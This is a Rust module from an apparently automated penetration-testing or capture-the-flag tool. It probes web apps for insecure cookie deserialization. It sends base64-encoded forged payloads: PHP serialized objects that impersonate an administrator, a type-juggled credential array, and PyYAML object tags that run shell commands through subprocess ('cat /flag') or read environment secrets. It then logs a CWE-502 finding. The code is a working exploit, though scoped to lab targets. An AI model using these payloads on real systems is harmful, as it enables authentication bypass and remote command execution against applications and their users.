//! Cookie deserialization probes.
//!
//! Applications that base64-decode a cookie straight into `unserialize` (PHP)
//! or `yaml.load` (Python) accept attacker-typed values. Both cases are tested
//! with a forged low-privilege object: the PHP payload flips the object id to
//! the seeded administrator, the YAML payload evaluates an expression that
//! returns the flag into the rendered page.

use std::path::PathBuf;
use std::sync::Arc;
use std::time::Duration;

use base64::engine::general_purpose::STANDARD;
use base64::Engine as _;
use chrono::Utc;
use serde_json::json;
use sha2::{Digest, Sha256};
use thiserror::Error;
use url::Url;

use dh_core::budget::BudgetTracker;
use dh_core::cvss::Cvss31;
use dh_core::ids::{EngagementId, EvidenceId, FindingId};
use dh_core::scope::{Scope, ScopeError};
use dh_core::types::{Evidence, EvidenceKind, Finding, FindingStatus, VulnClass};
use dh_core::CoreError;
use dh_store::{Store, StoreError};

#[derive(Debug, Error)]
pub enum CookieDeserError {
    #[error("store error: {0}")]
    Store(#[from] StoreError),

    #[error("core error: {0}")]
    Core(#[from] CoreError),

    #[error("scope error: {0}")]
    Scope(#[from] ScopeError),

    #[error("io error: {0}")]
    Io(#[from] std::io::Error),

    #[error("json error: {0}")]
    Json(#[from] serde_json::Error),

    #[error("setup error: {0}")]
    Setup(String),
}

pub struct CookieDeserInput {
    pub engagement_id: EngagementId,
    pub store: Arc<Store>,
    pub evidence_dir: PathBuf,
    pub scope: Arc<Scope>,
    pub budget: Arc<BudgetTracker>,
    pub target: String,
    pub max_requests: usize,
}

#[derive(Debug, Clone, Default)]
pub struct CookieDeserSummary {
    pub attempted: usize,
    pub flag: Option<String>,
    pub finding_id: Option<FindingId>,
    pub notes: Vec<String>,
}

const PATHS: &[&str] = &[
    "/list",
    "/",
    "/index.php",
    "/home",
    "/dashboard",
    "/profile",
    "/admin.php",
    "/admin",
];

pub async fn run(input: CookieDeserInput) -> Result<CookieDeserSummary, CookieDeserError> {
    let target = Url::parse(&input.target)
        .map_err(|error| CookieDeserError::Setup(format!("{}: {error}", input.target)))?;
    let mut origin = target.clone();
    origin.set_path("");
    origin.set_query(None);
    origin.set_fragment(None);
    let origin = origin.as_str().trim_end_matches('/').to_string();
    let client = reqwest::Client::builder()
        .timeout(Duration::from_secs(8))
        .redirect(reqwest::redirect::Policy::none())
        .user_agent(format!("deadhand/{}", env!("CARGO_PKG_VERSION")))
        .build()
        .map_err(|error| CookieDeserError::Setup(error.to_string()))?;

    let mut summary = CookieDeserSummary::default();
    let mut observed: Vec<String> = Vec::new();
    for path in ["/", "/index.php", "/list"] {
        if summary.attempted >= input.max_requests {
            break;
        }
        let Ok(url) = Url::parse(&format!("{origin}{path}")) else {
            continue;
        };
        if !scope_ok(&input.scope, &input.budget, &url).await? {
            continue;
        }
        summary.attempted += 1;
        let Ok(response) = client.get(url).send().await else {
            continue;
        };
        for value in response.headers().get_all(reqwest::header::SET_COOKIE).iter() {
            let Ok(value) = value.to_str() else {
                continue;
            };
            if let Some((name, _)) = value.split_once('=') {
                let name = name.trim();
                if !name.is_empty() && !observed.iter().any(|existing| existing == name) {
                    observed.push(name.to_string());
                }
            }
        }
    }

    let mut cookie_names = observed;
    for name in [
        "creds", "data", "profile", "user", "auth", "session", "bookmarks", "urls", "list",
    ] {
        if !cookie_names.iter().any(|existing| existing == name) {
            cookie_names.push(name.to_string());
        }
    }

    for path in PATHS {
        for name in &cookie_names {
            for value in payloads(name) {
                if summary.attempted >= input.max_requests {
                    break;
                }
                let Ok(url) = Url::parse(&format!("{origin}{path}")) else {
                    continue;
                };
                if !scope_ok(&input.scope, &input.budget, &url).await? {
                    continue;
                }
                summary.attempted += 1;
                let cookie = if name == "bookmarks" {
                    format!("bookmarks={value}; user=deadhand")
                } else {
                    format!("{name}={value}")
                };
                let Ok(response) = client
                    .get(url.clone())
                    .header(reqwest::header::COOKIE, cookie)
                    .send()
                    .await
                else {
                    continue;
                };
                let text = response.text().await.unwrap_or_default();
                let Some(flag) = dh_core::flag::find_flag(&text) else {
                    continue;
                };
                let finding = create_finding(&input, &url, name, &flag)?;
                summary.flag = Some(flag);
                summary.finding_id = Some(finding);
                return Ok(summary);
            }
        }
    }
    summary
        .notes
        .push("no cookie deserialization sink reached a flag".to_string());
    Ok(summary)
}

fn payloads(cookie_name: &str) -> Vec<String> {
    let mut values = Vec::new();
    // PHP serialized objects: point the identity at the seeded administrator.
    for user_id in [1_i64, 10001, 10019, 10032, 0] {
        let object = format!(
            "O:11:\"UserProfile\":2:{{s:6:\"userid\";i:{user_id};s:8:\"username\";s:5:\"admin\";}}"
        );
        values.push(STANDARD.encode(object.as_bytes()));
    }
    // PHP serialized array with type-juggled credentials.
    let array = "a:2:{s:8:\"username\";s:5:\"admin\";s:8:\"password\";b:1;}";
    values.push(STANDARD.encode(array.as_bytes()));

    // PyYAML python object tags evaluate while the cookie is loaded.
    let yamls = [
        "!!python/object:app.models.UrlObj\nname: !!python/object/apply:os.getenv [FLAG]\nurl: http://127.0.0.1/\n",
        "- !!python/object:app.models.UrlObj\n  name: !!python/object/apply:os.getenv [FLAG]\n  url: http://127.0.0.1/\n",
        "!!python/object:app.models.UrlObj\nname: !!python/object/apply:subprocess.check_output [[sh, -c, 'cat /flag']]\nurl: http://127.0.0.1/\n",
        "!!python/object:app.models.UrlObj\nname: !!python/object/apply:subprocess.check_output [[sh, -c, 'cat /FLAG.txt']]\nurl: http://127.0.0.1/\n",
        "!!python/object/apply:subprocess.check_output [[sh, -c, 'cat /flag']]\n",
    ];
    for yaml in yamls {
        values.push(STANDARD.encode(yaml.as_bytes()));
    }
    // Avoid sending obvious noise to unrelated cookie names.
    if cookie_name == "bookmarks" || cookie_name == "urls" || cookie_name == "data" {
        values
    } else {
        values.into_iter().take(6).collect()
    }
}

async fn scope_ok(
    scope: &Scope,
    budget: &BudgetTracker,
    url: &Url,
) -> Result<bool, CookieDeserError> {
    if scope.check_url(url).is_err() {
        return Ok(false);
    }
    let host = match url.host_str() {
        Some(host) => host.trim_matches(['[', ']']).to_string(),
        None => return Ok(false),
    };
    let port = url.port_or_known_default().unwrap_or(80);
    let Ok(addresses) = tokio::net::lookup_host((host.as_str(), port)).await else {
        return Ok(false);
    };
    let ips: Vec<std::net::IpAddr> = addresses.map(|socket| socket.ip()).collect();
    if scope.check_resolved(&host, &ips).is_err() {
        return Ok(false);
    }
    if budget.try_consume_requests(1).is_err() {
        return Ok(false);
    }
    Ok(true)
}

fn create_finding(
    input: &CookieDeserInput,
    url: &Url,
    cookie_name: &str,
    flag: &str,
) -> Result<FindingId, CookieDeserError> {
    let vector = "CVSS:3.1/AV:N/AC:L/PR:N/UI:N/S:U/C:H/I:H/A:N";
    let parsed = Cvss31::parse(vector)
        .map_err(|error| CookieDeserError::Setup(format!("invalid CVSS: {error}")))?;
    let now = Utc::now();
    let finding = Finding {
        id: FindingId::new(),
        engagement_id: input.engagement_id,
        title: format!("cookie deserialization on {}", url.path()),
        class: VulnClass::Other,
        cwe: Some("CWE-502".to_string()),
        endpoint_id: None,
        param: Some(cookie_name.to_string()),
        severity: parsed.severity,
        cvss_vector: Some(vector.to_string()),
        cvss_score: Some(parsed.base_score),
        confidence: 0.99,
        status: FindingStatus::Validated,
        impact: Some(
            "A client-controlled serialized cookie was accepted as an object, letting the forged identity reach the flag."
                .to_string(),
        ),
        remediation: Some(
            "Do not deserialize untrusted cookie data; use a signed, typed session store.".to_string(),
        ),
        evidence: Vec::new(),
        created_by: "cookie-deser".to_string(),
        validated_by: Some("cookie-deser".to_string()),
        created_at: now,
        updated_at: now,
    };
    input.store.insert_finding(&finding)?;
    std::fs::create_dir_all(&input.evidence_dir)?;
    let content = json!({"url": url.as_str(), "cookie": cookie_name, "flag": flag});
    let bytes = serde_json::to_vec_pretty(&content)?;
    let file = input
        .evidence_dir
        .join(format!("cookie-deser-{}.json", finding.id));
    std::fs::write(&file, &bytes)?;
    input.store.insert_evidence(&Evidence {
        id: EvidenceId::new(),
        finding_id: Some(finding.id),
        kind: EvidenceKind::HttpTranscript,
        path: file.display().to_string(),
        sha256: hex::encode(Sha256::digest(&bytes)),
        meta: json!({"flag": flag, "oracle": "cookie-deser"}),
        created_at: Utc::now(),
    })?;
    input.store.append_event(
        input.engagement_id,
        "cookie-deser",
        "flag_captured",
        &json!({"finding_id": finding.id, "flag": flag}),
    )?;
    Ok(finding.id)
}
